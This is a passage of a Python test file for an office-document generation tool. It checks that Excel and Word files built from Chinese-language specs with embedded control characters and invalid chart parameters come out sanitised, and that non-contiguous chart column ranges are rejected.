                        "headers": ["指标\x00", "Q1\x07", "Q2\x0c", "Q3\x1f"],
                        "rows": [
                            ["营收\x00", 100, 120, 150],
                            ["毛利率\x01", 0.65, 0.68, 0.70],
                        ],
                        "freeze_panes": "NOT_A_CELL!!\x00",
                        "number_formats": {"B": "#,##0\x0c", "C\x00": "#,##0.0\x1f"},
                        "row_formats": {"毛利率\x01": "0.00%\x0b"},
                        "cell_formats": {"B3": "0.0%\x00bad"},
                        "charts": [
                            {
                                "type": "bar",
                                "title": "坏参数纵表图\x00\x0b",
                                "x_title": "类别\x07",
                                "y_title": "金额\x1f",
                                "row_start": "abc",
                                "row_end": {"x": 1},
                                "width": "huge",
                                "height": -5,
                                "position": "NOT_A_CELL!!",
                            },
                            {
                                "type": "line",
                                "title": "坏参数行向图\x00",
                                "category_row": "hdr",
                                "row_start": "bad",
                                "row_end": {"y": 2},
                                "width": "wide",
                                "height": {"h": 1},
                                "position": "ZZZZ99999999",
                            },
                            {
                                "type": "bar",
                                "title": "倒置区间应被跳过",
                                "row_start": 99,
                                "row_end": 2,
                                "position": "F40",
                            },
                        ],
                    }
                ],
            },
        },
    )
    assert res["ok"] is True, res
    assert res["verification"]["ok"] is True
    assert res["chart_count"] == 2
    warnings = res.get("warnings") or []
    assert len(warnings) >= 6, warnings

    xlsx_path = tmp_path / "resilient_charts.xlsx"
    with zipfile.ZipFile(xlsx_path, "r") as zf:
        for member in zf.namelist():
            if member.endswith((".xml", ".rels")):
                xml_text = zf.read(member).decode("utf-8")
                assert _XML_ILLEGAL_CTRL_RE.search(xml_text) is None, f"Illegal XML ctrl char in {member}"

    wb = load_workbook(str(xlsx_path), data_only=False)
    try:
        ws = wb["经营数据"]
        assert ws["B3"].number_format == "0.0%bad"
        assert ws["C3"].number_format == "#,##0.0"
        assert ws["B4"].number_format == "0.00%"
        assert ws["C4"].number_format == "0.00%"
        assert len(ws._charts) == 2
        assert ws.freeze_panes == "A3"
    finally:
        wb.close()

    rd = reg.execute("office_document", {"action": "read_xlsx", "path": "resilient_charts.xlsx"})
    assert rd["ok"] is True


def test_p2_9_create_docx_sanitizes_xml_control_chars_across_all_elements(tmp_path: Path):
    from docx import Document
    from coworker.tools.office_docs import _XML_ILLEGAL_CTRL_RE

    reg = _registry(tmp_path)
    res = reg.execute(
        "office_document",
        {
            "action": "create_docx",
            "path": "docs/sanitized.docx",
            "title": "标题\x00含控制字符\x0b",
            "subtitle": "副标题\x07\x0c清洗验证",
            "spec": {
                "author": "作者\x00名称",
                "header": "页眉\x01内容\x1f",
                "footer": "页脚\x02内容\x0b",
                "font": "PingFang SC\x00",
                "cjk_font": "PingFang SC\x08",
                "blocks": [
                    {"type": "heading", "level": "bad", "text": "块标题\x00一"},
                    {"type": "paragraph", "text": "块正文\x0b段落\x0c内容"},
                    {"type": "bullets", "items": ["块要点\x00甲", "块要点\x1f乙"]},
                    {"type": "numbered", "items": ["块编号\x07一"]},
                    {"type": "callout", "title": "块提示\x00标题", "text": "块提示\x0b正文"},
                    {
                        "type": "table",
                        "title": "块表格\x00标题",
                        "headers": ["列A\x00", "列B\x0b"],
                        "rows": [["值1\x01", "值2\x1f"]],
                    },
                ],
                "sections": [
                    {
                        "heading": "章节\x00标题",
                        "level": "invalid",
                        "paragraphs": ["章节正文\x00\x0b正常保留"],
                        "bullets": ["列表项\x0c一"],
                        "numbered": ["序号项\x08一"],
                        "callout": {"title": "章节提示\x00", "text": "章节提示正文\x0b"},
                        "table": {
                            "title": "章节表\x07",
                            "headers": ["项\x00", "值\x0c"],
                            "rows": [{"项\x00": "指标甲\x0b", "值\x0c": "98.5%\x1f"}],
                        },
                    },
                    {
                        "heading": "纯文本 Callout\x01",
                        "callout": "字符串提示\x00\x0b安全落盘",
                    },
                ],
            },
        },
    )
    assert res["ok"] is True, res
    assert res["verification"]["ok"] is True

    docx_path = tmp_path / "docs" / "sanitized.docx"
    with zipfile.ZipFile(docx_path, "r") as zf:
        for member in zf.namelist():
            if member.endswith((".xml", ".rels")):
                xml_text = zf.read(member).decode("utf-8")
                assert _XML_ILLEGAL_CTRL_RE.search(xml_text) is None, f"Illegal XML ctrl char in {member}"

    doc = Document(str(docx_path))
    all_text = "\n".join(p.text for p in doc.paragraphs)
    assert "标题含控制字符" in all_text
    assert "块提示标题" in all_text
    assert "章节正文正常保留" in all_text
    assert "字符串提示安全落盘" in all_text
    assert doc.tables[0].cell(1, 0).text == "值1"
    assert doc.tables[1].cell(1, 0).text == "指标甲"
    assert doc.tables[1].cell(1, 1).text == "98.5%"

    preview = extract_office_preview("docs/sanitized.docx", [tmp_path], base_root=tmp_path)
    assert preview["ok"] is True


def test_p2_10_create_xlsx_row_oriented_chart_rejects_non_contiguous_data_cols(tmp_path: Path):
    from openpyxl import load_workbook

    reg = _registry(tmp_path)
    # 1. Exact red-team repro: non-contiguous ["B", "D"] MUST be rejected (never silently swallow C!)
    for bad_cols in (["B", "D"], [2, 4], ["D", "B"], ["C", "B"]):
        out = tmp_path / "non_contiguous.xlsx"
        res = reg.execute(
            "office_document",
            {
                "action": "create_xlsx",
                "path": "non_contiguous.xlsx",
                "spec": {
                    "sheets": [
                        {
                            "name": "S1",
                            "headers": ["指标", "Q1", "Q2", "Q3"],
                            "rows": [["收入", 100, 200, 300]],
                            "charts": [
                                {
                                    "type": "bar",
                                    "title": "非连续列测试",
                                    "category_row": 1,
                                    "series_rows": [2],
                                    "data_cols": bad_cols,
                                }
                            ],
                        }
                    ]
                },
            },
        )
        assert res["ok"] is False, f"Expected rejection for data_cols={bad_cols!r}"
        assert res["code"] == "invalid_chart_spec"
        assert "contiguous" in res["error"].lower()
        if bad_cols in (["B", "D"], [2, 4], ["D", "B"]):
            assert "C" in res["error"]
        assert not out.exists()

    # 2. Contiguous subset not starting right after label_col (["C", "D"]) succeeds with exact $C$2:$D$2
    res_sub = reg.execute(
        "office_document",
        {
            "action": "create_xlsx",
            "path": "contiguous_subset.xlsx",
            "spec": {
                "sheets": [
                    {
                        "name": "S1",
                        "headers": ["指标", "Q1", "Q2", "Q3"],
                        "rows": [["收入", 100, 200, 300]],
                        "charts": [
                            {
                                "type": "line",
                                "title": "仅绘 Q2-Q3",
                                "category_row": 1,
                                "series_rows": [2],
                                "data_cols": ["C", "D"],
                            }
                        ],
                    }
                ]
            },
        },
    )
    assert res_sub["ok"] is True, res_sub
    wb = load_workbook(str(tmp_path / "contiguous_subset.xlsx"), data_only=False)
    try:
        ch = wb["S1"]._charts[0]
        refs = [s.val.numRef.f for s in ch.series]
        assert refs == ["'S1'!$C$2:$D$2"]
        cat_ref = ch.series[0].cat.numRef or ch.series[0].cat.strRef
        assert cat_ref is not None and cat_ref.f == "'S1'!$C$1:$D$1"
    finally:
        wb.close()

    # 3. Column-oriented non-contiguous data_cols=["B", "D"] still builds distinct series without swallowing C
    res_col = reg.execute(
        "office_document",
        {
            "action": "create_xlsx",
            "path": "col_non_contiguous.xlsx",
            "spec": {
                "sheets": [
                    {
                        "name": "Vert",
                        "headers": ["季度", "收入", "中间列C", "利润"],
                        "rows": [["Q1", 100, 999, 40], ["Q2", 120, 888, 55]],
                        "charts": [
                            {
                                "type": "bar",
                                "title": "跳过C列",
                                "category_col": 1,
                                "data_cols": ["B", "D"],
                            }
                        ],
                    }
                ]
            },
        },
    )
    assert res_col["ok"] is True, res_col
    wb2 = load_workbook(str(tmp_path / "col_non_contiguous.xlsx"), data_only=False)
    try:
        refs2 = [s.val.numRef.f for s in wb2["Vert"]._charts[0].series]
        assert any("$B$" in r for r in refs2)
        assert any("$D$" in r for r in refs2)
        assert not any("$C$" in r for r in refs2)
    finally:
        wb2.close()
